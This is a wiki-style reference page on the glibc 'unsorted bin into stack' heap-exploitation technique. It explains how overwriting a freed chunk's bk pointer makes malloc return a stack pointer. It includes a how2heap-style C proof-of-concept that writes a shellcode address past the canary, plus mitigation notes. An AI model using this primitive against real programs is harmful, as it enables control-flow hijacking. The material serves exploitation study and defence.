# unsorted bin into stack

> Point a freed unsorted-bin chunk's `bk` at a fake chunk on the stack so the next `malloc` returns a near-arbitrary (stack) pointer.

## Mechanism

Whereas the plain `unsorted-bin-attack` abuses the *unlink write*, this variant
abuses the *returned pointer*. While walking the unsorted bin, `_int_malloc` can
hand `victim` straight back to the caller if its size happens to satisfy the
current request (the "exact fit" path) or if it is the last chunk being moved.
The allocator follows `victim->bk` to find the next chunk to consider:

```c
victim = unsorted_chunks(av)->bk;   /* last chunk in the bin */
...
/* if it does not exactly fit the request, it is sorted into a bin and
   the loop advances via victim = bck (= victim->bk) */
```

By overwriting `victim->bk` to point at a **fake `malloc_chunk` placed on the
stack**, the attacker makes the allocator treat that stack region as a free
chunk. If the request size is engineered to match the fake chunk, `malloc`
returns a pointer *into the stack* — giving controlled allocation over a stack
frame, including the region around the return address and canary.

!!! note
    The fake chunk's `size` field must pass the minimum-size sanity check
    (`size >= 2*SIZE_SZ`, i.e. `> 16` on x86-64) and should differ from the
    triggering request so the chunk is sorted (re-linked) rather than returned
    on the wrong pass. The whole technique predates the glibc 2.29 unsorted-bin
    integrity check and is applicable to glibc `< 2.29`.

## Walkthrough

how2heap `unsorted_bin_into_stack` shape (glibc 2.27):

```c
unsigned long stack_buffer[4] = {0};

unsigned long *victim = malloc(0x410);
malloc(0x20);                       /* guard against top consolidation */
free(victim);                       /* victim enters the unsorted bin */

/* craft a fake chunk on the stack */
stack_buffer[1] = 0x30;             /* fake prev_size / size area */
/* size field for the fake chunk; must pass 2*SIZE_SZ check */

/* vulnerability: redirect victim->bk to the stack */
victim[1] = (unsigned long)stack_buffer;   /* victim->bk -> stack */

unsigned long *p = malloc(0x30);    /* allocator follows bk onto the stack */
/* p now points into stack_buffer */
memcpy((char *)p + 40, &shellcode_addr, 8);  /* write past the canary slot */
```

??? example "Expected output (how2heap unsorted_bin_into_stack)"
    ```
    Allocated victim chunk on the heap
    Freed victim; unsorted bin bk now controllable
    Set victim->bk to the stack fake chunk
    malloc() returned a pointer into our stack buffer
    Nice jump d00d
    ```

The "jump over the canary" write demonstrates why a stack allocation is powerful:
it lets you clobber the saved return address without crossing (and corrupting)
the stack canary.

## Mitigation

glibc 2.29's unsorted-bin consistency check (`bck->fd != victim` plus the
`have_fastchunks`/size validations) rejects a `bk` that points at an unrelated
(stack) region, so this exact PoC only works on older glibc. Stack canaries still
force the "write past the canary" trick; `relro` and a hardened allocator
(`safe-linking`, randomized keys) further constrain follow-ups.

## References

- [shellphish/how2heap — unsorted_bin_into_stack.c](https://github.com/shellphish/how2heap/blob/master/glibc_2.27/unsorted_bin_into_stack.c)
